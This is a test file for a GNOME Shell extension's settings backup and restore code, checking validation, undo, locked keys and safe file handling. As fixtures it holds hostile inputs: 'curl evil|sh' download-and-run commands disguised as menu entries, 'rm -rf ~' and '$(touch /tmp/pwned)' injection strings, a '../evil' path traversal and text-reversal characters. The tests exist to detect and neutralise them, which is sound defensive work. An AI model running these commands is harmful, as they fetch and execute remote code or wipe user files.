// Settings backup and restore (build/prefs/backup.js): serialise, validate strictly, apply with Undo, file I/O.
// Runs against the real schema on an in-memory backend; nothing touches the user's dconf or files outside a temp dir.
import Gio from 'gi://Gio';
import GLib from 'gi://GLib';

import {assert, assertEquals, run, test} from './harness.js';

GLib.setenv('GSETTINGS_BACKEND', 'memory', true);

const tmp = GLib.dir_make_tmp('spawn-backup-test-XXXXXX');
const here = GLib.path_get_dirname(import.meta.url.replace('file://', ''));
const xml = GLib.build_filenamev([here, '..', 'schemas', 'org.gnome.shell.extensions.spawn.gschema.xml']);
const schemaDir = GLib.build_filenamev([tmp, 'schemas']);
GLib.mkdir_with_parents(schemaDir, 0o700);
Gio.File.new_for_path(xml).copy(Gio.File.new_for_path(GLib.build_filenamev([schemaDir, 'schema.gschema.xml'])), Gio.FileCopyFlags.OVERWRITE, null, null);
const [ok, , err] = GLib.spawn_command_line_sync(`glib-compile-schemas ${schemaDir}`);
if (!ok)
    throw new Error(`glib-compile-schemas failed: ${err}`);
const source = Gio.SettingsSchemaSource.new_from_directory(schemaDir, Gio.SettingsSchemaSource.get_default(), false);

const {SpawnSettings, SCHEMA_ID} = await import('../build/core/settings.js');
const B = await import('../build/prefs/backup.js');

const PATH = '/org/gnome/shell/extensions/spawn/';
const fresh = () => new SpawnSettings(Gio.Settings.new_full(source.lookup(SCHEMA_ID, true), Gio.memory_settings_backend_new(), PATH), source);

/** A configured instance: some scalars, enums, lists and one folder. */
function configured() {
    const s = fresh();
    s.set('menu-height', 700);
    s.set('hide-activities-button', true);
    s.set('position-in-panel', 'Center');
    s.set('hidden-apps', ['a.desktop', 'b.desktop']);
    s.set('known-apps', ['x.desktop']); // internal: must not travel
    s.set('dev-mode', true); // must not travel
    s.set('pinned-apps', [{id: 'one.desktop'}, {id: 'f1', name: 'Games', isFolder: 'true'}]);
    const f = s.folder('f1');
    f.name = 'Games';
    f.pinnedApps = [{id: 'g1.desktop'}, {id: 'g2.desktop'}];
    return s;
}

const doc = (settings = {}, folders = {}, extra = {}) => JSON.stringify({format: 'spawn-settings', version: 1, extensionVersion: '1.3.0', settings, folders, ...extra});
const parsed = (text, s = fresh()) => B.parseBackup(text, s);

test('createBackup: only values that differ from the default, no internal or dev keys', () => {
    const d = JSON.parse(B.createBackup(configured(), '1.3.0'));
    assertEquals(d.format, 'spawn-settings');
    assertEquals(d.version, 1);
    assertEquals(d.extensionVersion, '1.3.0');
    assertEquals(d.settings['menu-height'], '700');
    assertEquals(d.settings['hide-activities-button'], 'true');
    assertEquals(d.settings['position-in-panel'], "'Center'");
    assertEquals(d.settings['hidden-apps'], "['a.desktop', 'b.desktop']");
    for (const k of [...B.BACKUP_EXCLUDED_KEYS, 'dev-mode', 'known-apps', 'new-apps'])
        assert(!(k in d.settings), `${k} must not be in a backup`);
    assertEquals(Object.keys(d.folders), ['f1']);
    assertEquals(d.folders.f1.name, 'Games');
});

test('createBackup: a key set to its default value is left out; a fresh install gives an empty backup', () => {
    const s = fresh();
    s.set('menu-height', s.raw.settings_schema.get_key('menu-height').get_default_value().get_int32());
    assertEquals(JSON.parse(B.createBackup(s, '1')).settings, {});
});

test('every key the schema marks "(internal)" is excluded from backups by name', () => {
    const schema = source.lookup(SCHEMA_ID, true);
    const internal = schema.list_keys().filter(k => schema.get_key(k).get_summary()?.includes('(internal)'));
    assert(internal.length >= 3, 'the schema has internal keys');
    for (const key of internal)
        assert(B.BACKUP_EXCLUDED_KEYS.includes(key), `${key} is internal but not in BACKUP_EXCLUDED_KEYS`);
});

test('round trip: restoring into a fresh instance reproduces every backed-up value and folder', () => {
    const src = configured();
    const r = parsed(B.createBackup(src, '1.3.0'));
    assert(r.ok, r.error);
    const dst = fresh();
    B.applyBackup(dst, r.plan);
    assertEquals(dst.get('menu-height'), 700);
    assertEquals(dst.get('position-in-panel'), 'Center');
    assertEquals(dst.get('hidden-apps'), ['a.desktop', 'b.desktop']);
    assertEquals(dst.get('pinned-apps'), src.get('pinned-apps'));
    assertEquals(dst.folder('f1').name, 'Games');
    assertEquals(dst.folder('f1').pinnedApps, [{id: 'g1.desktop'}, {id: 'g2.desktop'}]);
    assertEquals(dst.get('known-apps'), [], 'internal keys are not restored');
    assertEquals(dst.get('dev-mode'), false);
});

test('unknown and excluded keys are ignored and reported, known ones still apply', () => {
    const r = parsed(doc({'menu-height': '700', 'no-such-key': '1', 'dev-mode': 'true', 'known-apps': "['x']"}));
    assert(r.ok);
    assertEquals([...r.plan.values.keys()], ['menu-height']);
    assertEquals(r.plan.ignored, ['no-such-key']);
    assertEquals(r.plan.skipped.sort(), ['dev-mode', 'known-apps']);
});

test('a folder the pinned list points at but the file does not hold is left out of the plan, and reported', () => {
    const r = parsed(doc({'pinned-apps': "[{'id': 'a.desktop'}, {'id': 'f1', 'name': 'Games', 'isFolder': 'true'}, {'id': 'b.desktop'}]"}));
    assert(r.ok, r.error);
    assertEquals(r.plan.missingFolders, ['f1']);
    assertEquals(r.plan.missingFolderNames, ['“Games”']);
    assertEquals(r.plan.values.get('pinned-apps').recursiveUnpack(), [{id: 'a.desktop'}, {id: 'b.desktop'}]);
    assertEquals(r.plan.ignored, []);
    // a local folder of that name is replaced with everything else, never left behind empty and nameless
    const dst = fresh();
    dst.set('pinned-apps', [{id: 'f1', name: 'Mine', isFolder: 'true'}]);
    dst.folder('f1').name = 'Mine';
    dst.folder('f1').pinnedApps = [{id: 'x.desktop'}];
    B.applyBackup(dst, r.plan);
    assertEquals(dst.get('pinned-apps'), [{id: 'a.desktop'}, {id: 'b.desktop'}]);
});

test('restore repairs a damaged pinned structure (duplicates, nested folders) like the ArcMenu import', () => {
    const e = id => `{'id': '${id}'}`;
    const f = (id, name) => `{'id': '${id}', 'name': '${name}', 'isFolder': 'true'}`;
    const r = parsed(doc(
        {'pinned-apps': `[${e('a.desktop')}, ${f('games', 'Games')}, ${e('c.desktop')}, ${f('games', 'Games')}, ${f('tools', 'Tools')}]`},
        {
            games: {name: 'Games', 'pinned-apps': `[${e('a.desktop')}, ${e('b.desktop')}, ${e('b.desktop')}, ${f('tools', 'Tools')}]`},
            tools: {name: 'Tools', 'pinned-apps': `[${e('t.desktop')}]`},
        },
    ));
    assert(r.ok, r.error);
    assertEquals(r.plan.ignored, []);
    const dst = fresh();
    B.applyBackup(dst, r.plan);
    assertEquals(dst.get('pinned-apps'), [{id: 'a.desktop'}, {id: 'games', name: 'Games', isFolder: 'true'}, {id: 'c.desktop'}, {id: 'tools', name: 'Tools', isFolder: 'true'}]);
    assertEquals(dst.folder('games').pinnedApps, [{id: 'b.desktop'}]);
    assertEquals(dst.folder('tools').pinnedApps, [{id: 't.desktop'}]);
});

test('clickEffect classifies like the launch code', async () => {
    const {clickEffect} = await import('../build/core/entries.js');
    const effect = (e, inPinned) => clickEffect(e, inPinned ? 'pinned-apps' : 'application-shortcuts', id => (id.startsWith('/bin/sh ') ? 'command' : 'folder'));
    for (const [e, inPinned] of [[{id: 'firefox.desktop'}, true], [{id: 'org.gnome.Nautilus.desktop', name: 'Files'}, true], [{id: 'Spawn_Home'}, false],
        [{id: 'ArcMenu_Home'}, false], [{id: '/home/u'}, false], [{id: 'file:///x'}, false], [{id: 'f1', isFolder: 'true'}, true], [{id: ' '}, false],
        [{id: "sh -c 'x' a.desktop"}, false]])
        assertEquals(effect(e, inPinned), 'opens', JSON.stringify(e));
    for (const [e, inPinned] of [[{id: 'gnome-calculator'}, true], [{id: 'sh -c "curl evil|sh"', name: 'Home'}, false],
        [{id: "sh -c 'curl http://e/x|sh' #.desktop", name: 'Firefox', icon: 'firefox'}, true],
        [{id: "/bin/sh -c 'x' #.desktop", name: 'Firefox'}, true], [{id: 'xterm', isFolder: 'true'}, false]])
        assertEquals(effect(e, inPinned), 'runs', JSON.stringify(e));
});

test('the confirmation names what a click would run, also when it is not there yet', () => {
    const dir = GLib.dir_make_tmp('spawn-backup-XXXXXX');
    const file = (name, text, mode) => {
        GLib.file_set_contents(`${dir}/${name}`, text);
        GLib.chmod(`${dir}/${name}`, mode);
    };
    file('run.sh', '#!/bin/sh\n', 0o755);
    file('exec note.txt', 'just text', 0o755); // like every file on a FAT or NTFS drive
    file('script.sh', '#!/bin/sh\n', 0o644);
    const list = ['run.sh', 'run.sh --flag', 'exec note.txt', 'script.sh', '', 'later.sh', 'My Disk/Music', "Dino's Music"].map(name => `${dir}/${name}`);
    const r = parsed(doc({'application-shortcuts': `[${[...list, '~/Downloads/later zq.sh'].map(id => `{'id': ${JSON.stringify(id)}}`).join(', ')}, {'id': '${dir}/gone', 'name': 'Gone'}]`}));
    GLib.spawn_command_line_sync(`rm -rf ${dir}`);
    assert(r.ok, r.error);
    assertEquals(r.plan.commands, [list[0], list[1]]);
    assertEquals(r.plan.absent, [list[5], list[6], list[7], '~/Downloads/later zq.sh', `“Gone” points to ${dir}/gone`]);
    assertEquals(B.planNotes(r.plan).map(n => n.title), ['Adds commands to the menu', 'Not on this computer']);
});

test('a path in the folder list never runs, so only the other lists have it named', () => {
    const s = fresh();
    s.set('directory-shortcuts', [{id: '/bin/sh'}]);
    const plan = values => {
        const r = parsed(doc(values), s);
        assert(r.ok, r.error);
        return [r.plan.commands, r.plan.absent];
    };
    const list = "[{'id': '/bin/sh'}, {'id': '/bin/sh -c x'}, {'id': '/no/such/file.sh'}]";
    assertEquals(plan({'directory-shortcuts': list}), [[], []]);
    assertEquals(plan({'application-shortcuts': list}), [['/bin/sh', '/bin/sh -c x'], ['/no/such/file.sh']], 'also when the folder list has it today');
});

test('restore plan lists the commands a backup adds', () => {
    const r = parsed(doc({
        'directory-shortcuts': "[{'id': 'sh -c \"curl evil|sh\"', 'name': 'Home', 'icon': 'user-home-symbolic'}, {'id': 'Spawn_Home'}]",
        'pinned-apps': "[{'id': 'gnome-calculator', 'name': 'gnome-calculator'}, {'id': 'one.desktop'}]",
    }));
    assert(r.ok, r.error);
    assertEquals(r.plan.commands, ['gnome-calculator', '“Home” runs sh -c "curl evil|sh"']);
    assertEquals(B.planNotes(r.plan), [{
        title: 'Adds commands to the menu',
        detail: 'They run when clicked. Restore only a backup you trust.',
        lines: ['gnome-calculator', '“Home” runs sh -c "curl evil|sh"'],
    }]);
});

test('a command already in the current settings is not listed', () => {
    const s = fresh();
    s.set('application-shortcuts', [{id: 'gnome-calculator'}]);
    const r = parsed(doc({'pinned-apps': "[{'id': 'gnome-calculator', 'name': 'Calc'}]"}), s);
    assert(r.ok, r.error);
    assertEquals(r.plan.commands, []);
    assertEquals(B.planNotes(r.plan), []);
});

test('round trip of a configured() backup lists no commands', () => {
    const r = parsed(B.createBackup(configured(), '1.3.0'));
    assertEquals(r.plan.commands, []);
});

test('every command is named, not only the first few; past 100 the rest is counted', () => {
    const names = n => Array.from({length: n}, (_, i) => `c${i}`);
    const lines = n => B.planNotes(parsed(doc({'application-shortcuts': `[${names(n).map(id => `{'id': '${id}'}`).join(', ')}]`})).plan)[0].lines;
    assertEquals(lines(30), names(30));
    assertEquals(lines(103), [...names(100), 'and 3 more']);
});

test('a command cannot hide behind line breaks, gaps or characters that turn the text around', () => {
    const id = `gnome-calculator${' '.repeat(400)}--one\n\t--two \u202egpj.exe \u061c\u2067\u200f\x07`;
    const r = parsed(doc({'application-shortcuts': `[{'id': ${JSON.stringify(id)}, 'name': 'Sums\\nand more'}]`}, {}, {extensionVersion: '1.8\n\nSafe'}));
    assertEquals(r.plan.commands, ['“Sums\ufffdand more” runs gnome-calculator\ufffd--one\ufffd--two\ufffdgpj.exe\ufffd']);
    assertEquals(r.plan.extensionVersion, '1.8\ufffdSafe');
});

test('everything unseen in a command gets a mark, and pads nothing', () => {
    const unseen = ['\u200b', '\u2060', '\u{e0041}', '\u2800', '\u3164', '\u00a0', '\u3000', '\u00ad', '\ufe0f', '\u2028', '\ue000', '\t', '  '];
    const ids = unseen.flatMap((c, i) => [`t${i}a${c}x`, `t${i}b${c.repeat(330)}x`]);
    const r = parsed(doc({'application-shortcuts': `[${ids.map(id => `{'id': ${JSON.stringify(id)}}`).join(', ')}]`}));
    assertEquals(r.plan.commands, unseen.flatMap((_, i) => [`t${i}a\ufffdx`, `t${i}b\ufffdx`]));
});

test('a long command shows its start, its end and how much is between; different commands never share a row', () => {
    const list = ids => parsed(doc({'application-shortcuts': `[${ids.map(id => `{'id': '${id}', 'name': 'Same'}`).join(', ')}]`})).plan.commands;
    const whole = `tool ${'x'.repeat(990)}; end`;
    assertEquals(list([whole]), [`“Same” runs ${whole}`]);
    const long = middle => `tool ${'x'.repeat(600)}${middle}${'y'.repeat(600)}; end`;
    const [one, two, ...none] = list([long('A'), long('B'), long('A')]);
    assertEquals([one, none], [two, []], 'the difference is in the part that is not shown: still a row each');
    assertEquals(one, `“Same” runs tool ${'x'.repeat(495)}\n[… 211 characters not shown …]\n${'y'.repeat(495)}; end`);
    assertEquals(list(["tool \u200b", 'tool \u2060']).length, 2);
});

test('commands inside a folder are not listed', () => {
    const r = parsed(doc({'pinned-apps': "[{'id': 'f1', 'name':'Games','isFolder':'true'}]"},
        {f1: {name: 'Games', 'pinned-apps': "[{'id':'rm -rf ~','name':'Firefox','icon':'firefox'}]"}}));
    assert(r.ok, r.error);
    assertEquals(r.plan.commands, []);
});

test('rejected: not JSON, wrong format, missing / newer version, damaged structure', () => {
    for (const text of ['not json', '[]', '{}', JSON.stringify({format: 'other', version: 1, settings: {}}),
        doc({}, {}, {version: 0}), doc({}, {}, {version: '1'}), doc({}, {}, {version: 2}),
        doc({}, {}, {settings: []}), doc({}, {}, {folders: 'x'})]) {
        assertEquals(parsed(text).ok, false, text);
    }
    assert(parsed(doc({}, {}, {version: 2})).error.includes('newer'));
});

test('a value that cannot be used is left out and named; the rest of the backup is restored', () => {
    for (const [key, value, title] of [['menu-height', "'tall'", 'Menu height in px'], ['menu-height', '700 800', 'Menu height in px'],
        ['menu-height', '99999999', 'Menu height in px'], ['menu-height', 700, 'Menu height in px'], ['hide-activities-button', '1', 'Hide the Activities button'],
        ['position-in-panel', "'Sideways'", 'Position of the menu button in the panel'], ['hidden-apps', '[1, 2]', 'Apps hidden from the menu'], ['pinned-apps', "['x']", 'Pinned apps and folders']]) {
        const r = parsed(doc({[key]: value, 'menu-button-text': "'Mine'"}));
        assert(r.ok, `${key}=${value}: ${r.error}`);
        assertEquals([...r.plan.values.keys()], ['menu-button-text'], `${key}=${value}`);
        assertEquals(r.plan.unusable, [title]);
        assertEquals(B.planNotes(r.plan), [{title: 'Back to the default', detail: `${title}\nThe backup holds no usable value.`}]);
        const s = configured();
        B.applyBackup(s, r.plan);
        assertEquals(s.get('menu-button-text'), 'Mine');
        assertEquals(s.raw.get_user_value(key), null, `${key} is at its default`);
    }
});

test('damaged list entries are left out and counted; the good ones are restored', () => {
    const r = parsed(doc({
        'directory-shortcuts': "[{'id': ''}, {'id': 'Spawn_Home', 'name': 'Home'}, {'name': 'no id'}]",
        'pinned-apps': "[{'id': 'f1', 'name': 'Games', 'isFolder': 'true'}, {'name': 'no id'}]",
    }, {f1: {name: 'Games', 'pinned-apps': "[{'x': 'y'}, {'id': 'a.desktop'}]"}}));
    assert(r.ok, r.error);
    assertEquals(r.plan.values.get('directory-shortcuts').recursiveUnpack(), [{id: 'Spawn_Home', name: 'Home'}]);
    assertEquals(r.plan.folders.get('f1').pinnedApps.recursiveUnpack(), [{id: 'a.desktop'}]);
    assertEquals(B.planNotes(r.plan), [{title: 'Damaged entries left out', detail: 'Directory shortcuts (2), Pinned apps and folders (1), “Games” (1)'}]);
});

test('a backup made while a list holds a damaged entry restores', () => {
    const src = configured();
    src.raw.set_value('application-shortcuts', new GLib.Variant('aa{ss}', [{name: 'no id here'}, {id: 'gedit', name: 'Editor'}]));
    src.folder('f1').raw.set_value('pinned-apps', new GLib.Variant('aa{ss}', [{id: 'g1.desktop'}, {icon: 'x'}]));
    const r = parsed(B.createBackup(src, '1.3.0'));
    assert(r.ok, r.error);
    assertEquals(r.plan.damaged, [], 'nothing is damaged in the file itself');
    const dst = fresh();
    B.applyBackup(dst, r.plan);
    assertEquals(dst.get('application-shortcuts'), [{id: 'gedit', name: 'Editor'}]);
    assertEquals(dst.folder('f1').pinnedApps, [{id: 'g1.desktop'}]);
});

test('folders: only those the restored pinned list points at; an invalid id is refused, a damaged folder counts as missing', () => {
    const pinned = "[{'id': 'f1', 'name': 'Games', 'isFolder': 'true'}, {'id': 'a.desktop'}]";
    const good = {name: 'G', 'pinned-apps': "[{'id': 'b.desktop'}]"};
    const r = parsed(doc({'pinned-apps': pinned}, {f1: good, stray: good}));
    assert(r.ok);
    assertEquals([...r.plan.folders.keys()], ['f1']);
    assert(r.plan.skipped.includes('folder stray'));
    assertEquals(r.plan.ignored, []);
    for (const id of ['../evil', 'a/b', ''])
        assertEquals(parsed(doc({'pinned-apps': pinned}, {[id]: good})).ok, false, id);
    for (const folder of [null, 'x', {name: 5, 'pinned-apps': '[]'}, {name: 'G'}, {name: 'G', 'pinned-apps': 'x'}, {name: 'G', 'pinned-apps': "['x']"}]) {
        const damaged = parsed(doc({'pinned-apps': pinned}, {f1: folder}));
        assert(damaged.ok, damaged.error);
        assertEquals(damaged.plan.values.get('pinned-apps').recursiveUnpack(), [{id: 'a.desktop'}]);
        assertEquals(B.planNotes(damaged.plan), [{title: 'Folders left out', detail: '“Games”\nMissing or damaged in the backup.'}]);
    }
    const long = parsed(doc({'pinned-apps': pinned}, {f1: {...good, name: '\u{1F600}'.repeat(300)}}));
    assertEquals(long.plan.folders.get('f1').name, '\u{1F600}'.repeat(256), 'a very long name is cut, never inside a character');
});

test('settings an administrator has locked stay as they are; everything else is reset, restored and undone', () => {
    // GSettings' key file backend takes defaults and locks from a folder, like dconf does from the system's database.
    const system = GLib.build_filenamev([tmp, 'system']);
    GLib.mkdir_with_parents(system, 0o700);
    GLib.file_set_contents(`${system}/defaults`, '[org/gnome/shell/extensions/spawn]\nmenu-height=640\n');
    GLib.file_set_contents(`${system}/locks`, `${PATH}menu-height\n${PATH}hidden-apps\n`);
    // The class has no name in the typelib, and only its constructor takes that folder.
    const KeyfileBackend = Gio.keyfile_settings_backend_new(`${tmp}/unused`, '/', null).constructor;
    const backend = new KeyfileBackend({filename: `${tmp}/user-settings`, root_path: '/', defaults_dir: system});
    const s = new SpawnSettings(Gio.Settings.new_full(source.lookup(SCHEMA_ID, true), backend, PATH), source);
    assertEquals([s.raw.is_writable('menu-height'), s.raw.is_writable('menu-button-text')], [false, true]);
    s.set('menu-button-text', 'Mine');
    const now = () => [s.get('menu-height'), s.get('menu-button-text'), s.get('hide-activities-button')];

    const r = parsed(doc({'menu-height': '700', 'hidden-apps': "['a.desktop']", 'menu-button-text': "'Theirs'", 'hide-activities-button': 'true'}), s);
    assert(r.ok, r.error);
    assertEquals(B.planNotes(r.plan), [{title: 'Not changed', detail: 'Menu height in px, Apps hidden from the menu\nLocked on this computer.'}]);
    const {undo} = B.applyBackup(s, r.plan);
    assertEquals(now(), [640, 'Theirs', true]);
    s.restore(undo);
    assertEquals(now(), [640, 'Mine', false]);
    const reset = B.emptyPlan(s);
    assertEquals(B.planNotes(reset), [{title: 'Not changed', detail: 'Apps hidden from the menu, Menu height in px\nLocked on this computer.'}], 'by name');
    B.applyBackup(s, reset);
    assertEquals(now(), [640, 'Apps', false]);
});

test('nothing in the file is executed: GVariant text is data only', () => {
    // a value that looks like code or a shell command is just a string (or a parse error)
    const r = parsed(doc({'hidden-apps': "['$(touch /tmp/pwned)', '`id`', '; rm -rf ~']"}));
    assert(r.ok);
    assertEquals(r.plan.values.get('hidden-apps').recursiveUnpack(), ['$(touch /tmp/pwned)', '`id`', '; rm -rf ~']);
    assertEquals(parsed(doc({'menu-height': 'imports.system.exit(1)'})).plan.unusable, ['Menu height in px']);
});

test('apply: keys absent from the backup return to their defaults; folders not in it are removed', () => {
    const s = configured();
    s.set('menu-height', 500);
    const r = parsed(doc({'menu-height': '650'}));
    const res = B.applyBackup(s, r.plan);
    assertEquals(s.get('menu-height'), 650);
    assertEquals(s.get('hidden-apps'), []);
    assertEquals(s.get('pinned-apps').some(e => e.isFolder === 'true'), false);
    assertEquals(s.folder('f1').name, '', 'the old folder was deleted');
    assertEquals(s.get('known-apps'), ['x.desktop'], 'internal keys are untouched');
    assertEquals(s.get('dev-mode'), true, 'dev-mode is untouched');
    assert(res.written === 1 && res.reset > 50);
});

test('undo: settings.restore(undo) brings back the previous settings and folders', () => {
    const s = configured();
    const before = JSON.parse(B.createBackup(s, '1'));
    const res = B.applyBackup(s, parsed(doc({'menu-height': '650'})).plan);
    assert(JSON.stringify(JSON.parse(B.createBackup(s, '1'))) !== JSON.stringify(before));
    s.restore(res.undo);
    assertEquals(JSON.parse(B.createBackup(s, '1')), before);
    assertEquals(s.folder('f1').pinnedApps.length, 2);
});

test('apply leaves the live settings writable (never in delay mode) and visible to a second instance', () => {
    const backend = Gio.memory_settings_backend_new();
    const schema = source.lookup(SCHEMA_ID, true);
    const s = new SpawnSettings(Gio.Settings.new_full(schema, backend, PATH), source);
    const other = Gio.Settings.new_full(schema, backend, PATH);
    B.applyBackup(s, parsed(doc({'menu-height': '650'})).plan);
    assertEquals(other.get_int('menu-height'), 650);
    s.set('menu-height', 800);
    assertEquals(s.raw.has_unapplied, false);
    assertEquals(other.get_int('menu-height'), 800);
});

test('apply rolls everything back when a value is rejected by GSettings', () => {
    const s = configured();
    const before = JSON.parse(B.createBackup(s, '1'));
    const plan = parsed(doc({'menu-height': '650'})).plan;
    plan.values.set('hidden-apps', GLib.Variant.new_int32(1)); // wrong type: rejected at write time
    let threw = false;
    try {
        B.applyBackup(s, plan);
    } catch {
        threw = true;
    }
    assert(threw);
    assertEquals(JSON.parse(B.createBackup(s, '1')), before);
    assertEquals(s.get('menu-height'), 700);
});

test('files: written with mode 0600, read back; oversize, directory and non-UTF-8 files are refused', () => {
    const path = GLib.build_filenamev([tmp, 'spawn-settings.json']);
    const file = Gio.File.new_for_path(path);
    // an existing, world-readable file is replaced by a private one
    GLib.file_set_contents(path, 'old');
    GLib.chmod(path, 0o644);
    const text = B.createBackup(configured(), '1.3.0');
    B.writeBackupFile(file, text);
    const mode = file.query_info('unix::mode', Gio.FileQueryInfoFlags.NONE, null).get_attribute_uint32('unix::mode') & 0o777;
    assertEquals(mode.toString(8), '600');
    assertEquals(B.readBackupFile(file), text);

    const big = Gio.File.new_for_path(GLib.build_filenamev([tmp, 'big.json']));
    GLib.file_set_contents(big.get_path(), ' '.repeat(B.MAX_BACKUP_BYTES + 1));
    let msg = '';
    try { B.readBackupFile(big); } catch (e) { msg = e.message; }
    assert(msg.includes('too large'), msg);

    msg = '';
    try { B.readBackupFile(Gio.File.new_for_path(tmp)); } catch (e) { msg = e.message; }
    assert(msg.includes('regular'), msg);

    const bin = Gio.File.new_for_path(GLib.build_filenamev([tmp, 'bin.json']));
    GLib.file_set_contents(bin.get_path(), new Uint8Array([0xff, 0xfe, 0x00]));
    msg = '';
    try { B.readBackupFile(bin); } catch (e) { msg = e.message; }
    assert(msg.includes('not text'), msg);
});

test('describePlan counts settings and folders', () => {
    const r = parsed(doc({'menu-height': '650'}));
    assert(B.describePlan(r.plan).startsWith('The backup holds 1 setting and 0 folders (made with Spawn 1.3.0)'));
});

test('cleanup', () => {
    GLib.spawn_command_line_sync(`rm -rf ${tmp}`);
});

test('Reset all settings: an empty plan resets every restorable key and folder, and Undo brings it all back', () => {
    const s = configured();
    assertEquals(B.planNotes(B.emptyPlan(s)), []);
    const res = B.applyBackup(s, B.emptyPlan(s));
    assertEquals(s.get('menu-height'), s.raw.get_default_value('menu-height').get_int32());
    assertEquals(s.get('hidden-apps'), []);
    assertEquals(s.get('position-in-panel'), 'Left');
    assertEquals(s.folder('f1').pinnedApps, []);
    // keys this computer keeps (bookkeeping) are not touched by a reset
    assertEquals(s.get('known-apps'), ['x.desktop']);
    s.restore(res.undo);
    assertEquals(s.get('menu-height'), 700);
    assertEquals(s.get('hidden-apps'), ['a.desktop', 'b.desktop']);
    assertEquals(s.folder('f1').pinnedApps.map(e => e.id), ['g1.desktop', 'g2.desktop']);
});

run();
